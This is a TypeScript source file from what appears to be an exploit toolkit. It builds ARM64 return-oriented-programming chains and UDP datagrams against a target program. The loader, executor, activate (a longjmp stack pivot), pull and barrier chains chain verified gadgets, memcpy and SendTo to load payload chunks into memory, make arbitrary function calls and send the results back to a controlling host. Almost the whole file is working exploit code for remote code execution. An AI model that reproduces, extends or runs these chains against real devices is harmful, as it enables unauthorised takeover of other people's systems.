// Milestone B: 16-byte envelope, loader / executor / activate / pull
// / barrier datagram-B shapes.
// All new B shapes are PC-authored disposable ROP chains using only the
// verified Milestone-A gadgets and never main+0x1f5804.
import { align8, assertWordCount, checkAddr, checkLenRange, checkU32, checkU64, concatBytes, packWordsLE, type Word, zeros } from "./bytes.ts";
import {
  ARENA_SIZE,
  A_REGION_BYTES,
  BIG_B_BYTES,
  BIG_B_END_OFF,
  BIG_B_MAX_CALLS,
  BIG_B_OFF,
  B_REGION_OFF,
  ENVELOPE_OFF,
  EXECUTOR_HEADER_WORDS,
  EXECUTOR_MAX_CUT1_CALLS,
  EXECUTOR_OVERHEAD_WORDS,
  EXECUTOR_RECORD_WORDS,
  FD_SLOT_OFF,
  FRAG_ACK_BYTES,
  FRAG_HEADER_BYTES,
  FRAG_INBOUND_A_MAX,
  FRAG_INBOUND_B_MAX,
  FRAG_INBOUND_CHUNK_BYTES,
  FRAG_PAYLOAD_MAX,
  LOADER_CHAIN_WORDS,
  LOADER_PAYLOAD_OFF,
  MAX_CALLS,
  MAX_COMBINED_BYTES,
  BARRIER_CHAIN_WORDS,
  OUTPUT_BYTES,
  OUTPUT_OFFSET,
  OUTPUT_WORST_END_OFF,
  PULL_CHAIN_WORDS,
  REQUEST_OFFSET,
  RESUME_CTX_OFF,
} from "./constants.ts";
import { bCallWords, checkNoSideeffectWords, fdMinus, fragSendtoWords, packEnterJmpbuf, padAPad } from "./chain-helpers.ts";
import {
  MAIN_G_BR_X6,
  MAIN_G_ENTRY,
  MAIN_G_LDP_X0_X1,
  MAIN_G_LDR_X8_SP8,
  MAIN_G_MOV_X1_X19,
  MAIN_G_STORE_X0_X19,
  MAIN_G_STP_X0_X1,
  SDK_LONGJMP_BODY_VA,
  SDK_MEMCPY_VA,
  SDK_MULTIPOP_VA,
} from "../violet/index.ts";
import { execPassAckTag, fragHeaderWords, fragTotalFrags } from "./fragments.ts";
import type { CallRecord } from "./request.ts";
import type { BuiltChain } from "./rop.ts";

function checkRopStack(P: number, main: number, sdk: number): void {
  checkAddr("P", P, 16);
  checkAddr("main", main, 4096);
  checkAddr("sdk", sdk, 4096);
  if (P + ARENA_SIZE > 2 ** 40) {
    throw new RangeError(`arena P+0x${ARENA_SIZE.toString(16)} out of range`);
  }
}

// ---------------------------------------------------------------------------
// loader-B: copy one inbound chunk, idempotently.
// ---------------------------------------------------------------------------

/**
 * Raw B chain for loader-B: copy one inbound chunk, idempotently.
 *
 *   memcpy(target, P+0x40000, a_len)            // WAIT copied A_PAD there
 *   memcpy(target+a_len, P+B_REGION+LOADER_PAYLOAD_OFF, b_len)
 *   SendTo(fd, &ack8, 8, &pc_sa)                // ack8 = ack_tag
 *   longjmp(JWAIT)
 *
 * 54 words = 432 B. The caller appends the `b_len`-byte trailing payload
 * immediately after these bytes in the combined datagram; the 8-byte ack
 * literal lives in the last chain word (SendTo's unread longjmp-tail spare).
 */
export function buildLoaderB(P: number, main: number, sdk: number, target: number, aLen: number, bLen: number, ackTag: Word): BuiltChain {
  checkRopStack(P, main, sdk);
  checkAddr("target", target);
  checkLenRange("a_len", aLen, 0, FRAG_INBOUND_A_MAX);
  checkLenRange("b_len", bLen, 0, FRAG_INBOUND_B_MAX);
  if (aLen + bLen === 0) {
    throw new RangeError("loader chunk payload must be non-empty");
  }
  if (typeof ackTag === "number") checkU64("ack_tag", ackTag);
  const fdMinusVal = fdMinus(P);
  const memcpyAddr = sdk + SDK_MEMCPY_VA;
  const bPayloadAddr = P + B_REGION_OFF + LOADER_PAYLOAD_OFF;
  let words: Word[] = [sdk + SDK_MULTIPOP_VA, 0, 0, fdMinusVal];
  words.push(...bCallWords(main, sdk, fdMinusVal, memcpyAddr, target, P + REQUEST_OFFSET, aLen, 0));
  words.push(...bCallWords(main, sdk, fdMinusVal, memcpyAddr, target + aLen, bPayloadAddr, bLen, 0));
  assertWordCount(words.length, 32, "loader B pre-tail");
  const tailStart = words.length;
  const ackWordIndex = tailStart + 21;
  const ackAddr = P + B_REGION_OFF + ackWordIndex * 8;
  words.push(...fragSendtoWords(P, main, sdk, ackAddr, FRAG_ACK_BYTES, { index: 21, value: ackTag }));
  assertWordCount(words.length, LOADER_CHAIN_WORDS, "loader B");
  checkNoSideeffectWords(main, words, "loader B");
  if (B_REGION_OFF + (words.length * 8 + bLen) > RESUME_CTX_OFF) {
    throw new RangeError(
      `loader B ends at P+0x${(B_REGION_OFF + words.length * 8 + bLen).toString(16)}, ` +
        `overlapping the resident-VM resume context at P+0x${RESUME_CTX_OFF.toString(16)}`,
    );
  }
  const layout = {
    words: words.length,
    bytes: words.length * 8,
    target,
    aLen,
    bLen,
    ackTag,
    ackAddr,
    bPayloadAddr,
    payloadOffFromP: B_REGION_OFF + LOADER_PAYLOAD_OFF,
    chainEndOffFromP: B_REGION_OFF + words.length * 8,
  };
  return { bytes: packWordsLE(words), layout };
}

/**
 * Assemble one loader datagram: A_PAD(512) || loader B(432) || trailing.
 * Splits `chunkBytes` (1..1024 B) into first <=512 bytes in A_PAD and the
 * rest as loader-B trailing payload. Returns <= 1456 B (<=1472 limit).
 */
export function buildLoaderDatagram(P: number, main: number, sdk: number, target: number, chunkBytes: Uint8Array, ackTag: Word): Uint8Array {
  if (!(chunkBytes.length >= 1 && chunkBytes.length <= FRAG_INBOUND_CHUNK_BYTES)) {
    throw new RangeError(`loader chunk must be 1..${FRAG_INBOUND_CHUNK_BYTES} B, got ${chunkBytes.length}`);
  }
  const aLen = Math.min(chunkBytes.length, FRAG_INBOUND_A_MAX);
  const bLen = chunkBytes.length - aLen;
  const bChain = buildLoaderB(P, main, sdk, target, aLen, bLen, ackTag).bytes;
  const aPad = concatBytes(chunkBytes.slice(0, FRAG_INBOUND_A_MAX), zeros(A_REGION_BYTES - aLen));
  const datagram = concatBytes(aPad, bChain, chunkBytes.slice(FRAG_INBOUND_A_MAX));
  if (datagram.length > MAX_COMBINED_BYTES) {
    throw new RangeError(`loader datagram ${datagram.length} B > ${MAX_COMBINED_BYTES} B`);
  }
  return datagram;
}

// ---------------------------------------------------------------------------
// executor-B: header -> records -> reply (Cut-1 fast/final + Cut-2 split pass).
// ---------------------------------------------------------------------------

export interface BuildExecutorBOptions {
  readonly totalCount?: number;
  readonly resultIndexBase?: number;
  readonly sendFrag0?: boolean;
  readonly ackTag?: Word | undefined;
  readonly chainBaseOff?: number;
  readonly passIndex?: number;
  readonly passTotal?: number;
}

/**
 * Raw B chain for executor-B: header -> records -> reply.
 *
 * Cut-1 fast/final shape (`sendFrag0=true`): writes the 16-B envelope header
 * [FRAG_MAGIC<<32|nonce, total<<32|0] to ENVELOPE_OFF before records, runs
 * count call-triples storing each x0 at
 * P+0x4300+align8(outputBytes)+(resultIndexBase+i)*8, copies min(L,1400)
 * result bytes from P+0x4300 to ENVELOPE_OFF+0x10, SendTo(fd, ENV,
 * 16+frag0Len, &pc_sa), then longjmp(JWAIT). Size = (46 + 14*count)*8 B.
 *
 * Cut-2 split non-final pass (`sendFrag0=false`): 10-word no-write header
 * (keeps record frames at chain_base+0x50 for the RESUME contract), records,
 * then SendTo(fd, &ack8, 8, &pc_sa) and longjmp(JWAIT). It never writes the
 * envelope, so only the final pass can arm the lost-exec nonce probe.
 * Size = (32 + 14*count)*8 B.
 */
export function buildExecutorB(
  P: number,
  main: number,
  sdk: number,
  records: readonly CallRecord[],
  outputBytes: number,
  nonce: number,
  frag0Len: number | null,
  opts: BuildExecutorBOptions = {},
): BuiltChain {
  checkRopStack(P, main, sdk);
  const sendFrag0 = opts.sendFrag0 ?? true;
  const recs = records;
  if (!(recs.length >= 1 && recs.length <= BIG_B_MAX_CALLS)) {
    throw new RangeError(`executor count must be 1..${BIG_B_MAX_CALLS}, got ${recs.length}`);
  }
  const totalCount = opts.totalCount ?? recs.length;
  if (!(totalCount >= 1 && totalCount <= MAX_CALLS)) {
    throw new RangeError(`totalCount must be 1..${MAX_CALLS}, got ${totalCount}`);
  }
  const resultIndexBase = opts.resultIndexBase ?? 0;
  if (!Number.isInteger(resultIndexBase) || resultIndexBase < 0) {
    throw new RangeError(`resultIndexBase must be a non-negative int, got ${resultIndexBase}`);
  }
  if (resultIndexBase + recs.length > totalCount) {
    throw new RangeError(`resultIndexBase ${resultIndexBase} + count ${recs.length} exceeds totalCount ${totalCount}`);
  }
  const passIndex = opts.passIndex ?? 0;
  const passTotal = opts.passTotal ?? 1;
  if (passTotal < 1 || !(passIndex >= 0 && passIndex < passTotal)) {
    throw new RangeError(`passIndex must be 0..passTotal-1 (passTotal=${passTotal}), got ${passIndex}`);
  }
  if (sendFrag0 && passIndex !== passTotal - 1) {
    throw new RangeError("the final frag0 executor pass must be the last pass");
  }
  if (!sendFrag0 && passIndex === passTotal - 1) {
    throw new RangeError("the last executor pass must send frag0");
  }
  checkLenRange("outputBytes", outputBytes, 0, OUTPUT_BYTES);
  checkU32("nonce", nonce);
  const respLen = align8(outputBytes) + totalCount * 8;
  const total = fragTotalFrags(respLen);
  const wantFrag0 = Math.min(respLen, FRAG_PAYLOAD_MAX);

  let word0: Word | null;
  let word1: Word | null;
  let ackTag: Word | null;
  let resolvedFrag0Len: number | null;
  if (sendFrag0) {
    if (frag0Len === null) throw new RangeError("frag0Len must be set when sendFrag0=true");
    checkLenRange("frag0_len", frag0Len, 1, FRAG_PAYLOAD_MAX);
    if (frag0Len !== wantFrag0) {
      throw new RangeError(`frag0Len must be min(L,1400)=${wantFrag0} for L=${respLen}, got ${frag0Len}`);
    }
    resolvedFrag0Len = frag0Len;
    ackTag = null;
    [word0, word1] = fragHeaderWords(nonce, total, 0);
  } else {
    if (frag0Len !== null && frag0Len !== 0) {
      throw new RangeError(`non-final executor pass must not send frag0 (frag0Len=${frag0Len})`);
    }
    resolvedFrag0Len = null;
    ackTag = opts.ackTag ?? execPassAckTag(nonce, passIndex);
    if (typeof ackTag === "number") checkU64("ack_tag", ackTag);
    word0 = null;
    word1 = null;
  }
  const chainBaseOff = opts.chainBaseOff ?? (recs.length <= EXECUTOR_MAX_CUT1_CALLS ? B_REGION_OFF : BIG_B_OFF);
  if (chainBaseOff !== B_REGION_OFF && chainBaseOff !== BIG_B_OFF) {
    throw new RangeError(`chainBaseOff must be B_REGION_OFF (0x${B_REGION_OFF.toString(16)}) or BIG_B_OFF (0x${BIG_B_OFF.toString(16)}), got ${chainBaseOff}`);
  }
  const resultBase = P + OUTPUT_OFFSET + align8(outputBytes) + 8 * resultIndexBase;
  const lastSlot = resultBase + (recs.length - 1) * 8;
  if (lastSlot < P + OUTPUT_OFFSET || lastSlot + 16 > P + OUTPUT_WORST_END_OFF) {
    throw new RangeError(`executor result slots end at 0x${(lastSlot + 16).toString(16)}, outside [0x${(P + OUTPUT_OFFSET).toString(16)}, 0x${(P + OUTPUT_WORST_END_OFF).toString(16)})`);
  }
  const fdMinusVal = fdMinus(P);
  const multipop = sdk + SDK_MULTIPOP_VA;
  const env = P + ENVELOPE_OFF;
  let words: Word[];
  if (sendFrag0) {
    // 10-word entry: G_ENTRY frame sets x0=word0/x19=word1/x20=0 and jumps
    // G_MOV_X1_X19 -> G_STP_X0_X1 writes [x0,x1] to ENV; continuation
    // [multipop, fd_minus] starts the records.
    words = [main + MAIN_G_MOV_X1_X19, word0!, 0, word1!, 0, main + MAIN_G_STP_X0_X1, 0, env, multipop, fdMinusVal];
  } else {
    // 10-word no-write header, same record offset (0x50).
    words = [main + MAIN_G_LDP_X0_X1, 0, 0, 0, 0, 0, main + MAIN_G_LDR_X8_SP8, fdMinusVal, multipop, 0];
  }
  for (let index = 0; index < recs.length; index++) {
    const rec = recs[index]!;
    const resultSlot = resultBase + index * 8;
    words.push(rec.a0, rec.a1, rec.a2, rec.a3, 0, 0, rec.fn, 0, 0, main + MAIN_G_BR_X6, main + MAIN_G_STP_X0_X1, resultSlot, multipop, fdMinusVal);
  }
  if (sendFrag0) {
    words.push(...bCallWords(main, sdk, fdMinusVal, sdk + SDK_MEMCPY_VA, env + FRAG_HEADER_BYTES, P + OUTPUT_OFFSET, resolvedFrag0Len!, 0));
    words.push(...fragSendtoWords(P, main, sdk, env, FRAG_HEADER_BYTES + resolvedFrag0Len!));
    if (words.length !== EXECUTOR_OVERHEAD_WORDS + EXECUTOR_RECORD_WORDS * recs.length) {
      throw new Error("internal: executor B (frag0) word count mismatch");
    }
  } else {
    const tailStart = words.length;
    const ackWordIndex = tailStart + 21;
    const ackAddr = P + chainBaseOff + ackWordIndex * 8;
    words.push(...fragSendtoWords(P, main, sdk, ackAddr, FRAG_ACK_BYTES, { index: 21, value: ackTag! }));
    if (words.length !== EXECUTOR_HEADER_WORDS + EXECUTOR_RECORD_WORDS * recs.length + 22) {
      throw new Error("internal: executor B (ack) word count mismatch");
    }
  }
  if (words.length * 8 > BIG_B_BYTES) {
    throw new RangeError(`executor B chain ${words.length * 8} B exceeds big-B region ${BIG_B_BYTES} B`);
  }
  const chainEndOff = chainBaseOff + words.length * 8;
  if (chainBaseOff === BIG_B_OFF) {
    if (chainEndOff > BIG_B_END_OFF) {
      throw new RangeError(`big-B executor chain ends at P+0x${chainEndOff.toString(16)}, past BIG_B_END_OFF P+0x${BIG_B_END_OFF.toString(16)} (count=${recs.length}, max ${BIG_B_MAX_CALLS})`);
    }
  } else if (chainEndOff > RESUME_CTX_OFF) {
    throw new RangeError(`executor B chain ends at P+0x${chainEndOff.toString(16)}, overlapping the resident-VM resume context at P+0x${RESUME_CTX_OFF.toString(16)}`);
  }
  checkNoSideeffectWords(main, words, "executor B");
  const layout = {
    words: words.length,
    bytes: words.length * 8,
    count: recs.length,
    outputBytes,
    responseLen: respLen,
    frag0Len: resolvedFrag0Len,
    total,
    nonce,
    headerWord0: word0,
    headerWord1: word1,
    envelopeAddr: env,
    chainBase: P + chainBaseOff,
    headerWords: EXECUTOR_HEADER_WORDS,
    recordStride: EXECUTOR_RECORD_WORDS * 8,
    storeGadget: main + MAIN_G_STP_X0_X1,
    passIndex,
    passTotal,
    resultIndexBase,
    totalCount,
    sendFrag0,
    finalFrag0: sendFrag0,
    ackTag,
  };
  return { bytes: packWordsLE(words), layout };
}

/**
 * Combine A_PAD(0x200) || executor-B. `aPad` is request[:0x200] (padded with
 * zeros if shorter); undefined means zero A_PAD. Raises if the combined
 * datagram exceeds 1472 B (count>5 needs Cut 2 big-B).
 */
export function buildExecutorDatagram(
  P: number,
  main: number,
  sdk: number,
  records: readonly CallRecord[],
  outputBytes: number,
  nonce: number,
  frag0Len: number,
  aPad?: Uint8Array,
): BuiltChain {
  const bChain = buildExecutorB(P, main, sdk, records, outputBytes, nonce, frag0Len);
  const pad = padAPad(aPad);
  const datagram = concatBytes(pad, bChain.bytes);
  if (datagram.length > MAX_COMBINED_BYTES) {
    throw new RangeError(`executor datagram ${datagram.length} B > ${MAX_COMBINED_BYTES} B; count>5 needs Milestone B Cut 2 (big-B chunk-loader + activate)`);
  }
  return { bytes: datagram, layout: bChain.layout };
}

// ---------------------------------------------------------------------------
// activate-B (Cut 2 only): a longjmp pivot into the chunk-loaded big-B executor.
// ---------------------------------------------------------------------------

export interface BuildActivateBOptions {
  readonly passIndex?: number;
  readonly passTotal?: number;
  readonly outputBytes?: number;
  readonly chainBaseOff?: number;
  readonly headerWords?: number;
  readonly recordStride?: number;
  readonly storeGadget?: number;
}

/**
 * Raw tiny-B activate chain (Cut 2): longjmp pivot into big-B executor.
 *
 * Entered by WAIT's longjmp(&JB) as usual (pc=main+0x396c40,
 * sp=P+B_REGION_OFF). The 16-word call sequence calls the Ghidra-confirmed
 * sdk longjmp body with an inline 0xB0-byte jmp_buf appended at
 * P+B_REGION_OFF+0x80 whose x19=P+FD_SLOT_OFF, x30=main+0x396c40 (entry
 * gadget) and sp=P+BIG_B_OFF. longjmp restores x30/sp/x19 and branches to
 * main+0x396c40 with sp=P+0x80000, which consumes the chunk-loaded big-B
 * executor's own 4-word entry frame exactly as WAIT's JB would. Total raw B
 * = 304 B (16 words + 0xB0 jmp_buf); A_PAD is the caller's request[:0x200].
 */
export function buildActivateB(P: number, main: number, sdk: number, opts: BuildActivateBOptions = {}): BuiltChain {
  checkRopStack(P, main, sdk);
  const passIndex = opts.passIndex ?? 0;
  const passTotal = opts.passTotal ?? 1;
  if (passTotal < 1 || !(passIndex >= 0 && passIndex < passTotal)) {
    throw new RangeError(`passIndex must be 0..passTotal-1 (passTotal=${passTotal}), got ${passIndex}`);
  }
  const outputBytes = checkLenRange("output_bytes", opts.outputBytes ?? 0, 0, OUTPUT_BYTES);
  const chainBaseOff = opts.chainBaseOff ?? BIG_B_OFF;
  if (chainBaseOff !== BIG_B_OFF) {
    throw new RangeError(`activate only enters the big-B executor at BIG_B_OFF (0x${BIG_B_OFF.toString(16)}), got 0x${chainBaseOff.toString(16)}`);
  }
  const headerWords = opts.headerWords ?? EXECUTOR_HEADER_WORDS;
  if (!Number.isInteger(headerWords) || headerWords < 4) {
    throw new RangeError(`headerWords must be an int >= 4, got ${headerWords}`);
  }
  const recordStride = opts.recordStride ?? EXECUTOR_RECORD_WORDS * 8;
  if (!Number.isInteger(recordStride) || recordStride <= 0 || recordStride % 16 !== 0) {
    throw new RangeError(`recordStride must be a positive multiple of 16, got ${recordStride}`);
  }
  const storeGadget = checkAddr("storeGadget", opts.storeGadget ?? main + MAIN_G_STP_X0_X1, 4);
  const fdSlot = P + FD_SLOT_OFF;
  const fdMinusVal = fdSlot - 0x38;
  const chainBase = P + chainBaseOff;
  if (chainBase % 16 !== 0) {
    throw new RangeError(`big-B chain base is not 16-aligned: 0x${chainBase.toString(16)}`);
  }
  // chain words 0..15 precede the inline jmp_buf at B_REGION_OFF+0x80.
  const jbufAddr = P + B_REGION_OFF + 16 * 8;
  const words: Word[] = [
    // 4-word WAIT JB entry frame -> G_ENTRY ret target is word 0.
    sdk + SDK_MULTIPOP_VA,
    0,
    0,
    fdMinusVal,
    // 10-word multipop frame: x0=&jmp_buf, x1=1, x6=sdk+longjmp, x30=G_BR_X6.
    jbufAddr,
    1,
    0,
    0,
    0,
    0,
    sdk + SDK_LONGJMP_BODY_VA,
    0,
    0,
    main + MAIN_G_BR_X6,
    // G_BR_X6's 2-word frame (x30=x19 loaded then discarded by longjmp).
    0,
    0,
  ];
  if (words.length !== 16) throw new Error("internal: activate B pre-jmpbuf must be 16 words");
  const jbuf = packEnterJmpbuf(fdSlot, main + MAIN_G_ENTRY, chainBase);
  const raw = concatBytes(packWordsLE(words), jbuf);
  if (raw.length !== 16 * 8 + jbuf.length || raw.length !== 304) {
    throw new Error("internal: activate B must be 304 B");
  }
  checkNoSideeffectWords(main, words, "activate B");
  if (B_REGION_OFF + raw.length > ENVELOPE_OFF) {
    throw new RangeError("activate B overlaps ENVELOPE");
  }
  if (B_REGION_OFF + raw.length > RESUME_CTX_OFF) {
    throw new RangeError("activate B overlaps the resident-VM resume context");
  }
  const layout = {
    // Big-B executor geometry this activate pivots into.
    chainBase,
    headerWords,
    recordStride,
    storeGadget,
    outputBytes,
    passIndex,
    passTotal,
    // Activate chain's own geometry.
    activateChainBase: P + B_REGION_OFF,
    activateWords: raw.length / 8,
    words: raw.length / 8,
    bytes: raw.length,
    jmpbufAddr: jbufAddr,
    jmpbufBytes: jbuf.length,
    pivotGadget: sdk + SDK_LONGJMP_BODY_VA,
    entryPc: main + MAIN_G_ENTRY,
    entrySp: chainBase,
  };
  return { bytes: raw, layout };
}

/** COMBINED activate datagram: A_PAD(request[:0x200]) || activate-B. */
export function buildActivateDatagram(P: number, main: number, sdk: number, aPad: Uint8Array | undefined, opts: BuildActivateBOptions = {}): BuiltChain {
  const bChain = buildActivateB(P, main, sdk, opts);
  const datagram = concatBytes(padAPad(aPad), bChain.bytes);
  if (datagram.length > MAX_COMBINED_BYTES) {
    throw new RangeError(`activate datagram ${datagram.length} B > ${MAX_COMBINED_BYTES} B`);
  }
  return { bytes: datagram, layout: bChain.layout };
}

// ---------------------------------------------------------------------------
// pull-B[i]: re-send outbound fragment i, idempotently.
// ---------------------------------------------------------------------------

/**
 * Raw B chain for pull-B[i]: re-send outbound fragment i.
 *
 * Overwrites ONLY the envelope index word at ENV+8 with total<<32|i (leaving
 * ENV word0 = magic+nonce untouched, so pull-B[0] doubles as the lost-exec
 * probe), memcpy(ENV+0x10, P+0x4300+out_off, flen), SendTo(fd, ENV, 16+flen,
 * &pc_sa), longjmp(JWAIT). 42 words = 336 B; idempotent.
 */
export function buildPullB(P: number, main: number, sdk: number, nonce: number, total: number, i: number, outOff: number, flen: number): BuiltChain {
  checkRopStack(P, main, sdk);
  checkU32("nonce", nonce);
  checkU32("total", total);
  checkU32("i", i);
  if (total < 1) throw new RangeError(`total must be >= 1, got ${total}`);
  if (!(i >= 0 && i < total)) throw new RangeError(`i must be 0..total-1 (total=${total}), got ${i}`);
  checkLenRange("out_off", outOff, 0, ARENA_SIZE - OUTPUT_OFFSET);
  checkLenRange("flen", flen, 1, FRAG_PAYLOAD_MAX);
  if (outOff + flen > ARENA_SIZE - OUTPUT_OFFSET) {
    throw new RangeError(`out_off+flen 0x${(outOff + flen).toString(16)} exceeds arena payload reach 0x${(ARENA_SIZE - OUTPUT_OFFSET).toString(16)}`);
  }
  // Validate nonce/header shape without using the magic in the chain (pull
  // NEVER writes word0; it only writes word1 at ENV+8).
  const [, word1] = fragHeaderWords(nonce, total, i);
  const fdMinusVal = fdMinus(P);
  const env = P + ENVELOPE_OFF;
  let words: Word[] = [main + MAIN_G_STORE_X0_X19, word1, 0, env + 8, sdk + SDK_MULTIPOP_VA, fdMinusVal];
  words.push(...bCallWords(main, sdk, fdMinusVal, sdk + SDK_MEMCPY_VA, env + FRAG_HEADER_BYTES, P + OUTPUT_OFFSET + outOff, flen, 0));
  words.push(...fragSendtoWords(P, main, sdk, env, FRAG_HEADER_BYTES + flen));
  if (words.length !== PULL_CHAIN_WORDS) throw new Error("internal: pull B must be 42 words");
  checkNoSideeffectWords(main, words, "pull B");
  if (B_REGION_OFF + words.length * 8 > RESUME_CTX_OFF) {
    throw new RangeError("pull B overlaps the resident-VM resume context");
  }
  const layout = {
    words: words.length,
    bytes: words.length * 8,
    nonce,
    total,
    index: i,
    word1,
    outOff,
    flen,
    source: P + OUTPUT_OFFSET + outOff,
    envelopeAddr: env,
  };
  return { bytes: packWordsLE(words), layout };
}

/** COMBINED datagram (zero A_PAD || pull-B[i]) for retries/probes. */
export function buildPullDatagram(P: number, main: number, sdk: number, nonce: number, total: number, i: number, outOff: number, flen: number): Uint8Array {
  const bChain = buildPullB(P, main, sdk, nonce, total, i, outOff, flen).bytes;
  const datagram = concatBytes(zeros(A_REGION_BYTES), bChain);
  if (datagram.length > MAX_COMBINED_BYTES) {
    throw new RangeError(`pull datagram ${datagram.length} B > ${MAX_COMBINED_BYTES} B`);
  }
  return datagram;
}

// ---------------------------------------------------------------------------
// barrier-B (optional): drain queued stale loader duplicates.
// ---------------------------------------------------------------------------

/** Optional barrier-B: SendTo(fresh 8-B tag) + longjmp(JWAIT), 26 words. */
export function buildBarrierB(P: number, main: number, sdk: number, tag: Word): BuiltChain {
  checkRopStack(P, main, sdk);
  if (typeof tag === "number") checkU64("tag", tag);
  const fdMinusVal = fdMinus(P);
  let words: Word[] = [sdk + SDK_MULTIPOP_VA, 0, 0, fdMinusVal];
  const tailStart = words.length;
  const tagWordIndex = tailStart + 21;
  const tagAddr = P + B_REGION_OFF + tagWordIndex * 8;
  words.push(...fragSendtoWords(P, main, sdk, tagAddr, FRAG_ACK_BYTES, { index: 21, value: tag }));
  if (words.length !== BARRIER_CHAIN_WORDS) throw new Error("internal: barrier B must be 26 words");
  checkNoSideeffectWords(main, words, "barrier B");
  if (B_REGION_OFF + words.length * 8 > RESUME_CTX_OFF) {
    throw new RangeError("barrier B overlaps the resident-VM resume context");
  }
  const layout = { words: words.length, bytes: words.length * 8, tag, tagAddr };
  return { bytes: packWordsLE(words), layout };
}

/** COMBINED datagram (zero A_PAD || barrier-B). */
export function buildBarrierDatagram(P: number, main: number, sdk: number, tag: Word): Uint8Array {
  const bChain = buildBarrierB(P, main, sdk, tag).bytes;
  return concatBytes(zeros(A_REGION_BYTES), bChain);
}
